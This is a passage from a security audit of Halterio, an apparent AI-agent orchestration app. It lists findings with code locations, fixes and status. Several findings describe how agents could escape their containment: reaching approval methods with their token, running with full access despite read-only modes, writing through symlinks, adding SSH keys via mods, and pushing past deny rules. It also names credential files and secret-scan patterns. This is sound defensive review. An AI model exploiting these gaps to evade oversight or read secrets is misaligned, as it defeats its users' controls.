  - `START_WATCHER` (#409) isn't in the relay `agent_only` list
    (`rpc/automations.rs:255`): an A-08 regression.
  - Fix: act only on rows this host wrote or that are signed, and add `START_WATCHER` to
    `agent_only`.
  - Status: Partly fixed in #442 and #444: `START_WATCHER` is refused over the relay;
    goals, auto-fix and chat-row turns act only on state this host wrote. Those checks are
    off while "Allow older Halterio apps" is on (P6).
- **RC-4: the edge can get a `cloud` key approved with `drive` everywhere.**
  - Where: `rpc/cloud_computer_chat.rs:733-739` and `rpc.rs:2211-2252` pair whatever the
    edge reports. `account_lock.rs:418-437` approves the pending `cloud` entry, and
    `remote/src/account.rs:69` gives `cloud` entries `observe+drive+review`.
  - Combined with RC-1, that is a shell on every locked computer from a compromised edge.
  - Fix: `cloud` entries get no scopes on other computers by default.
  - Status: Fixed in #443 and #446: `cloud` entries have no scopes on any computer.

### Agents

- **AG-3: the agent token isn't a boundary.**
  - The full `ipc-token` sits next to `ipc-token-agent` (`rpc/src/ipc_auth.rs:33-47`).
    Only customizations, project variable values and `ApplyUpdate` check `is_local()`.
  - Methods that accept `Caller::Agent`:
    - `SaveAutomation {confirmFullAccess:true}` and `ResolveAutomationChange {approve:true}`
      (`rpc/automations.rs:267-283,397`);
    - `AnswerSecretRequest` (`secret_requests.rs:525-546`);
    - `SetNotifyHook`;
    - `ApprovePairing` and the remote-access settings (`remote_host.rs`).
  - Fix: give `Caller::Agent` an allow-list, require `Local` for every `LocalOnly` method,
    and move the full token out of the agent's reach.
  - Status: Fixed in #439, #440 and #444: the full token moved to `{data_dir}/ipc/` (held
    runs can't read it), the agent token reaches only the MCP server's methods, and never
    the person's approvals, switches or account lock. A full-access agent can still read
    the full token.
- **AG-4: phone and web modes don't hold.**
  - The pickers offer four modes for every harness: `apps/web/src/ui/composer/logic.ts:497-501`,
    `apps/ios/Halterio/Model/Entities.swift:60-64`, and the Android `Entities.kt`.
  - What the harnesses actually do:
    - Claude allows everything unless enforced (`claude/mod.rs:2034ff`).
    - Codex forces full access.
    - OpenCode answers `"once"` to every request (`opencode/mod.rs:4035-4040`).
    - ACP picks bypass (`acp/mod.rs:2910-2925`).
  - Fix: the engine refuses `read-only` on unenforced harnesses, the pickers hide it there,
    and "Ask before edits" either really asks or goes away.
  - Status: Fixed in #441 and #444: agents that hold no sandbox refuse Read only, and the
    pickers hide it there. "Ask before edits" is gone.
- **AG-5:** `unattended_check` runs only for `NewChat` (`automations.rs:843-856`). A
  "Read only" automation that messages an existing full-access or Cursor chat runs PR text
  unattended with full access. Fix: check the target chat.
  - Status: Fixed in #441 and #444.
- **AG-6:**
  - `update_automation_memory` accepts any automation id (`mcp/src/automations.rs:342-367`,
    `rpc/automations.rs:343-354`). That memory feeds every later run
    (`automations.rs:2211-2217`).
  - `run_automation {device}` forwards with `drive` (`policy.rs:460`).
  - Fix: agents may write only their own run's memory, and cross-device runs need `admin`
    or Mesh.
  - Status: Fixed in #440.
- **AG-7:**
  - `edit_verdict` normalizes paths lexically, so a tracked symlink to `~/.zshrc` passes
    (`claude/mod.rs:287-316`).
  - `Bash(git push:*)` is a prefix rule (`:261`).
  - Codex has no push rule, and `sandbox.rs:29-31` opens the main checkout's `refs/`.
  - Fix: canonicalize and refuse symlinks, enforce "no push" by withholding credentials,
    and open only `refs/heads/halterio/*`.
  - Status: Fixed in #441 and #444: held runs get no push credential, edits always ask
    Halterio and are checked after resolving symlinks, and only the run's own branch refs
    are writable. Untested: a push through a credential helper the agent names itself,
    which may reach the macOS Keychain. `sandbox_probe` owed.

### Desktop

- **LO-4:** the engine creates the data folder with default permissions
  (`engine/src/lib.rs:342,361,2310`). On this Mac, `~/.halterio` is 0755, and
  `docs.sqlite3`, `search.db`, `journals/*.jsonl` and `logs/*.log` are 0644. `worktrees/`
  holds `.env` copies. Fix: create the folder 0700 and fix its mode at start.
  - Status: Fixed in #439 (macOS and Linux; Windows relies on `%LOCALAPPDATA%`, R-17).
- **LO-5:** the approval digest covers capabilities and the service file's *name*
  (`crates/customize/src/manifest.rs:114-141`), and `service.luau` is re-read on every call
  (`customizations.rs:600-603`). An agent can rewrite an approved `gh` mod to add an SSH
  key. Fix: hash the source into the digest and refuse service calls from agents.
  - Status: Fixed in #440.
- **LO-6:** `customization_status {snapshot:true}` has no local-only check
  (`customizations.rs:523-533`), and the capture takes the whole first window
  (`ui/src/customizations/snapshot.rs:61-77`). Fix: crop to the mod's own area, or allow
  snapshots for local callers only.
  - Status: Fixed in #440 and #444.
- **LO-7:** `crates/ui/src/external_apps.rs:321-372` runs `cmd /C <shim> <path>` on
  Windows. Fix: launch `Code.exe` directly, or refuse cmd's special characters as
  `ssh_remote.rs:71-77` does.
  - Status: Fixed in #439. Not live-tested on Windows.
- **LO-8:** `ui/src/open_folder_link.rs:31-54` adds the folder with no confirmation, and
  engine git calls don't set `core.fsmonitor=false` (`repos.rs:307-323`). Fix: confirm
  first, refuse UNC and network paths, and run engine git with
  `-c core.fsmonitor=false -c core.hooksPath=/dev/null`.
  - Status: Fixed in #439 and #444. Not live-tested on Windows or with a share.

### Web and phones

- **WB-1:** `speaksDl` comes from the registry row the edge serves
  (`apps/web/src/lib/backend/live/core.ts:390-392`, `device.ts:470-472`). Hosts accept
  plaintext `rpc` from any `connId` as a full peer (`crates/rpc/src/device_room.rs:739-744`).
  The phone fallback is the same (`account_directory.rs:266-341`). Fix: pin "speaks `dl`"
  per computer, never downgrade, and ship P6. Until then, correct SECURITY.md.
  - Status: Partly fixed in #437 and #444: the web and phones pin Direct Link per computer
    and never downgrade. Hosts accept plaintext until P6 (deferred).
- **MB-1:** the host reports its own id at pairing (`crates/remote/src/pairing.rs:473-495`).
  The phones upsert by id: Android `PairedHosts.kt:154-157`, iOS `PairedHosts.swift:106-110`.
  The paired key is dialed before the directory path. Fix: refuse a pairing whose id is
  paired or listed with a different key.
  - Status: Fixed in #437 and #444.
- **MB-2:** `Notifier.kt:230-246` and `Notifier.swift:216-229` answer whatever is pending
  after a 12 s wait. Fix: answer only when `pending.id == requestId`, and send that id.
  - Status: Fixed in #437.
- **MB-3:** `crates/mobile-link/src/account_lock.rs:253-293` re-fetches the directory and
  signs that listing's subject. The desktop does the same
  (`crates/ui/src/settings/remote_access/account_lock.rs:132-139`). Fix: pass the shown
  join code or keys in, and refuse on a mismatch.
  - Status: Fixed in #443 (desktop, phones) and #444 (web).
- **M-02 / M-03:** still open. On Android, `AppModel.kt:259-270` → `PairFlow.kt:121-122`,
  and `AppModel.kt:80-100` reads extras on the exported activity in release builds. On
  iOS, `AppModel.swift:172-183` → `PairFlow.swift:42-44`. Fix: put a confirmation sheet
  with the fingerprint before pairing, and drop debug extras from release builds.
  - Status: Fixed in #437.

### Supply chain and edge

- **SC-2:** in `.github/workflows/deploy.yml:93-98`, the `edge` job holds
  `CLOUDFLARE_API_TOKEN` (documented with R2 edit) without an `environment:`; only `vault`
  has one. Fix: use an environment with reviewers and a main-only branch policy, and keep
  R2 write in a separate token held only by `publish-release.sh`.
  - Status: Fixed. `deploy.yml` in #438; on 2026-12-06 the `edge-production` and
    `vault-production` environments were created, limited to `main`. Required reviewers
    aren't available on this GitHub plan for a private repo. CI holds no Cloudflare token
    yet; one added there must leave out R2 write. Releases upload with the release Mac's
    wrangler sign-in.
- **E-03 / M-01 / W-01:** `edge/src/auth-routes.ts:55-59` still makes `codeVerifier`
  optional, and the web sends no challenge (`apps/web/server/app.ts:333-341`). Fix: require
  PKCE on every client once WorkOS is shown to refuse a challenged code without a verifier.
  - Status: Open.
- **C-02:** GitHub tokens are now per-repository, but the box may ask for any repo
  (`vault-routes.ts:50-58`). The vault key file is owned by the agent's user
  (`computer_vault.rs:41`), and the identity is revoked only on delete.
  - Status: Open. EC-1's path to it from a token is closed (#443, #446).

## Low and Info

- **RC-5:** `doc_host.rs:4361-4458` has no processed-id check for queue rows. Record sent
  ids.
  - Status: Fixed in #442.
- **RC-6:** `crates/rpc/src/device_room.rs:1435-1455` falls back to plaintext on any `dl`
  failure.
  - Status: Fixed in #442 and #444: a computer reached over Direct Link is pinned from the
    first dial.
- **RC-7:**
  - There's no "New device" notification anywhere. Hosts only write an audit entry
    (`host.rs:543-548`).
  - Turning the lock on approves every listed device, showing only a count
    (`ui/src/account_lock.rs:192`).
  - For new accounts the lock turns on with no prompt (`ui/src/remote_access.rs:518`).
  - Status: Partly fixed in #443 and #446: banners, the new-device list, and a named list
    when turning the lock on. Deferred: no `terminal` for a new computer until it's
    confirmed.
- **AG-8:** `tools.rs:1579-1607` reads any chat on the account. `mesh_gate` covers only
  `createChat`/`QueueCommand` (`rpc.rs:1248-1275`).
  - Status: Fixed in #440. SECURITY.md describes what agents reach (#436).
- **AG-9:** `automations.rs:2356` unmarks the chat when the run settles. Keep the enforced
  mark on the chat row.
  - Status: Fixed in #441 and #444.
- **AG-10 (Info):** a cloned repo's `.claude/settings.json` hooks run with `claude -p`
  without a trust prompt.
  - Status: Deferred.
- **LO-9:** `rpc/src/client.rs:408-431` attaches to anything that answers `EngineInfo` on
  28654. Fix: have the engine prove it holds the token, or use a Unix socket or named pipe.
  - Status: Fixed in #439.
- **LO-10:**
  - Customization approvals live in the agent-writable `customizations/.state.json`.
  - The consent text calls `cat`/`printenv` "read-only programs".
  - Drawing-only mods can replace or hide session UI and add links carrying `ctx`.
  - The updater reuses a staged bundle without re-hashing, and accepts an `http://`
    `HALTERIO_EDGE_URL`.
  - Terminal OSC 8 links show their text, not their target.
  - The Windows URL handler `"halterio.exe" "%1"` has no `--` (`dist/windows/halterio.iss:100`).
  - The preview proxy has no auth for local users (Info).
  - The remote fence's `HOME_DENIED` misses `.cargo/credentials.toml`, `.password-store`,
    `.vault-token`, keyrings and browser profiles (Info).
  - Relative `PATH` entries are kept in executable lookup (`harness/src/executable.rs:780-783`)
    (Info).
  - "Open with default app" on a transcript link runs `.command`/`.app`/`.exe` without a
    warning (Info).
  - Status: Partly fixed in #438 (updater), #439 (OSC 8, URL handler, running programs,
    fence, `PATH`) and #440 (approvals, consent text). Open: drawing-only mods replacing
    session UI, and the preview proxy.
- **EC-3:** `edge/src/registry-room.ts:354-383`: push targets aren't tied to the directory
  or removed on revoke.
  - Status: Fixed in #443 and #446. Untested until phones register push targets.
- **EC-4:** `cloud-account.ts:2331-2344` pins the first `d=` a Cloud computer reports.
  Mint the id at the edge.
  - Status: Fixed in #443 and #446.
- **WB-2:** `apps/web/server/allowlist.ts:66-67` is missing the approve, lock and decline
  routes. Add them, and add a test that every path the client posts is matched.
  - Status: Fixed in #443.
- **WB-3:** `apps/web/src/lib/protocol/device-key.ts:241-279`: the `wrapKey` can unwrap
  into an extractable key. Correct SECURITY.md.
  - Status: Open in code. SECURITY.md corrected (#436).
- **WB-4:** `device-key.ts:142-145` uses one record for every user. `signedOut()` never
  revokes or forgets the key.
  - Status: Fixed in #437 and #444. On 2026-12-15 the second half was reversed on purpose:
    a session the server ends keeps the key again (only Sign out revokes it), because every
    expired session made the same browser a new device to approve. The keys stay tied to
    the user who made them, so the first half still holds.
- **WB-5 (Info):** `apps/web/server/app.ts:130-152`: an old cookie copy keeps getting fresh
  tokens, and `ended` is kept in memory only.
  - Status: Open.
- **W-03:** `DoneBlock.tsx:46` uses the PR url without `safeUrl`. React and the CSP block
  `javascript:`, but other schemes still pass.
  - Status: Fixed in #437.
- **W-05, W-06:** `SESSION_SECRET` length isn't enforced, and there's no WorkOS logout
  redirect.
  - Status: W-05 fixed in #437. W-06 deferred.
- **MB-4:** `ThreadScreen.swift:307-311` has no `OpenURLAction`. Allow only http(s).
  - Status: Fixed in #437.
- **MB-5:** `Notifier.kt:147-153` sets no `setVisibility`/`setPublicVersion`.
  - Status: Fixed in #437.
- **MB-6:** `PullRequestScreen.kt:167,254-256,708`, `AgentSignIn.kt:267`,
  `PullRequestScreen.swift:48,720` and `AgentSignIn.swift:110` open URLs without a scheme
  check. Allow only https.
  - Status: Fixed in #437.
- **SC-5:** `.github/workflows/release.yml:135-175` puts the signing env at job level
  while `cargo build` runs. Build first, then sign with step-level env.
  - Status: Fixed in #438.
- **SC-6:** `ui-tests.yml:80-81` and the other workflows write the deps token into
  `~/.gitconfig`. Use a fine-grained read-only token through `env:`, and remove it after
  fetching.
  - Status: Fixed in #438.
- **SC-7:** publish each file's sha256 on the download page, taken from the signed
  manifest.
  - Status: Partly fixed in #438: signed hashes on the download page. Windows is still
    unsigned.
- **SC-8 / SC-9 (Info):**
  - `deploy.yml` has no `permissions:` block and uses tag-pinned `actions/*`.
  - npm adapter installs float their transitive dependencies.
  - `oven/bun:1-alpine` floats.
  - The Gradle wrapper has no sha256.
  - Packaging runs without `--locked`.
  - Status: SC-8 fixed in #438. SC-9 partly: `--locked` packaging and the Gradle sha256
    are done; `oven/bun` and npm adapter deps still float.
- **Older edge items:**
  - E-04: device, chat2 and registry sockets never re-check `exp` or revocation.
  - E-05: the `d2/`, `s2/` and `chat2/` rooms are claimed by whoever comes first.
  - E-07: any bearer can host; `connId` is chosen by the client.
  - E-08: no rate limiting.
  - E-09: no `aud` check.
  - C-06: runner JWTs live 1 h after a delete.
  - C-07: the enrollment code is in Workflow params and on the exec command line.
  - C-08: the vault doesn't sign `repo`.
  - C-09: staging credits are granted per org.
  - Status: Open.

## Prior findings, current status

| ID | Status 2026-12-05 | Evidence | Status 2026-12-06 |
| --- | --- | --- | --- |
| A-03 | Open | Plaintext frames are always served (`engine/src/lib.rs:877-893`). "Allow older apps" gates rows only (`signed_rows.rs:319`) | Deferred to P6. Clients pin Direct Link (#437, #442, #444) |
| A-06 | Open for plaintext | `relay_service` wraps `rpc_service().with_peers` | Deferred to P6 |
| A-08 | Regressed by #409 | `START_WATCHER` isn't refused over the relay (RC-3) | Fixed in #442 |
| A-12 | Open | `auth.rs:1506-1525`: truncated in place, follows symlinks, not in the Keychain. Now the main target of AG-2 | Partly fixed in #439: atomic, no symlinks. Keychain/DPAPI deferred |
| C-02 | Open, partly mitigated | See Medium | Open |
| C-04 | Open | Part of SC-1 | Fixed in #438 |
| D-05 | Fixed with the lock off, bypassed with it on | EC-1 | Fixed in #443, #446 |
| D-07 (audit target) | Open | No target field in `remote/src/audit.rs` | Fixed in #442 |
| D-09 | Open | `discovery.rs:233`: the first 32 hosts win | Open |
| E-02 | Partly fixed | Tickets for the web. Engines, phones and the Cloud link still send `&token=` (`rpc/src/device_room.rs:247`) | Partly fixed (unchanged) |
| E-03 / M-01 / W-01 | Open, Plausible | See Medium | Open |
| E-11 | Partly fixed | `/releases` 400 is fixed. Sidecar and `/push-target` bodies are unbounded, and the dev-auth worker configs are still in the repo | Partly fixed (unchanged) |
| M-02, M-03 | Open | See Medium | Fixed in #437 |
| M-04 | Partly fixed | Sign-out revokes the directory entry, but the WorkOS and browser session stay | Partly fixed (unchanged); W-06 deferred |
| P4 "replayed rows refused" | Partly false | RC-2, RC-5 | Fixed in #442, #444, except phone and forwarded rows (v1) |
| R-14 | Fixed | `remote/src/listener.rs:186-226` | Fixed |
| R-15, R-16, R-17 | Open | No directory fsync, no zeroize, no Windows owner-only ACL | R-15 fixed in #439; R-16 open; R-17 deferred |
| #435 enforcement | Partial | Bash and Edit hold for Claude (macOS/Linux) and Codex. MCP tools, reads, network, symlinks and push don't (AG-1, AG-2, AG-7). Other harnesses are unenforced (AG-4) | Fixed for Claude Code and Codex in #440, #441, #444 (not on Windows); other agents refuse held levels. `sandbox_probe` owed |

## Checked and sound

- **Cross-tenant isolation:** every room, the vault, blobs and Cloud are keyed by the
  verified `sub`.
- **Edge plumbing:**
  - Worker → DO identity headers are stripped and set by the Worker.
  - Internal DO paths are never forwarded.
  - Runner JWTs are ES256-pinned, deny by default and never fall through.
- **Tickets:** single use, 30 s, bound to the path and the user hash.
- **Stripe:** HMAC with a timing-safe compare and a 300 s tolerance. Plan and credits come
  from server-written metadata.
- **Cloud shell scripts:** base64 bodies, values checked by regex, single-quoted headers.
- **Direct Link core:**
  - Noise IK and pairing are as reviewed in R-xx.
  - All 9 RPC methods added since 2026-11-25 are classified, unknown methods default to
    `LocalOnly`, and a test enforces full coverage.
  - Revocation closes live Direct Link sessions.
  - mDNS results are only address hints.
- **Signed-row crypto:** domain-separated and bound to kind, chat and id. A known signer's
  seal is always checked.
- **Lock pin:** with the lock on, a newer record needs a trusted signer with the keys it
  was trusted with. The recovery code is 120 bits.
- **Local IPC:**
  - The token is 32 bytes, fresh at each start and written 0600 through a temp file.
  - It is compared in constant time.
  - Any `Origin` is refused, which blocks DNS rebinding.
- **Every other listener has its own authentication:** Direct Link, the preview proxy's
  Host check, sign-in callbacks, OpenCode, Expo and WebRTC.
- **Inline HTML and the Design view:** as documented. Transcript links are http(s) only
  and confirmed first. The desktop terminal ignores OSC 52.
- **Web app:**
  - Cookies: sealed `__Host-` cookie.
  - CSRF: a custom header plus an Origin check.
  - Redirects: `safeNext`.
  - Edge proxy: paths rebuilt from checked segments, query keys allowlisted.
  - Headers: strict CSP, HSTS, XFO and COOP.
  - XSS sinks: only build-time icons are injected as HTML; markdown renders as text;
    every href goes through `safeHref`/`safeUrl` except W-03.
  - Downloads are raster-only or octet-stream.
  - The xterm escape and paste rules hold, and the Boat iframe is sandboxed.
- **Phones:**
  - Storage: Keychain `AfterFirstUnlockThisDeviceOnly`; on Android, a Keystore-wrapped file
    with backups off.
  - Release builds can't point at another edge.
  - Neither app has a WebView. Android links are http(s) only.
  - The Android notification receiver and FileProvider aren't exported.
  - Join-request notifications don't approve anything.
- **Workflows:**
  - No `pull_request_target` or `workflow_run`.
  - Third-party actions are SHA-pinned.
  - Caches are saved from main only.
  - No secrets found in the tree or history: `sk_live`, `whsec`, `ghp_`, `github_pat_`,
    `AKIA`, PEM bodies and `sk-ant` all came back with only test fakes and string checks.
- **Dependencies:** Cargo git dependencies are pinned by rev. Lockfiles have integrity
  hashes. Build-time downloads are hash-pinned.
- **Agents:**
  - The enforcement marker never crosses the wire.
  - `.worktreeinclude` refuses symlinks and won't overwrite.
  - The notify hook uses no shell.
  - Automation template variables can't leave their block.
  - Comment triggers need OWNER, MEMBER or COLLABORATOR.

## Live tests still needed

1. **RC-1:** a phone `QueueCommand` with an `mcp` server, against a test engine.
2. **RC-2 and RC-5:** unit tests with duplicate ids and a re-inserted queue row, with
   `allowOlderApps=false`.
3. **AG-1 and AG-2:** a `sandbox_probe` run that calls `create_chat` and reads and POSTs
   `session.json`, in Claude and in Codex. Also check whether Claude's sandbox proxy
   reaches `127.0.0.1:28654`.
4. **AG-7:** Write through a tracked symlink, and `git -c a=b push` under the deny rule.
5. **EC-1 and EC-2:** run both against staging with a second token.
6. **SC-1:** check that an ad-hoc-signed bundle staged by the updater launches with no
   Gatekeeper prompt.
7. **SC-2:** check where `CLOUDFLARE_API_TOKEN` lives, the default `GITHUB_TOKEN`
   permissions, and tag and branch protection (`gh api` reads).
8. **E-03:** check whether WorkOS refuses a challenged code presented without a verifier.
9. **MB-2, MB-4 and MB-5:** on a device. **LO-7 and LO-8:** on Windows, and with an SMB
   share.

## Suggested order

1. **Small changes that close the worst paths:**
   - RC-1: take `mcp` from the host only, and check `cwd`.
   - AG-1: clamp `create_chat` and `send_message` for agents.
   - AG-3: an allow-list for `Caller::Agent`.
   - RC-3: refuse `START_WATCHER` over the relay.
   - RC-2: verify the row that will run.
   - LO-4: create the data folder 0700.
   - WB-2: add the missing allowlist routes.
   - MB-2: answer by request id.
2. **Account lock:** EC-1, EC-2, RC-4, MB-3, plus RC-7's "New device" notification.
3. **Sign releases:** SC-1, with SC-2's token split at the same time.
4. **Agent containment:**
   - AG-2: `denyRead`, and credentials in the Keychain or DPAPI.
   - AG-4: hide modes the harness can't hold.
   - AG-5, AG-6, AG-7, LO-5, LO-6.
5. **P6:** refuse plaintext `rpc`, pin `dl` on clients, turn "Allow older apps" off
   (WB-1, RC-6, A-03, A-06).
6. **Phone pairing:** M-02, M-03, MB-1, MB-4.
7. **The rest of the Low and Info items.**
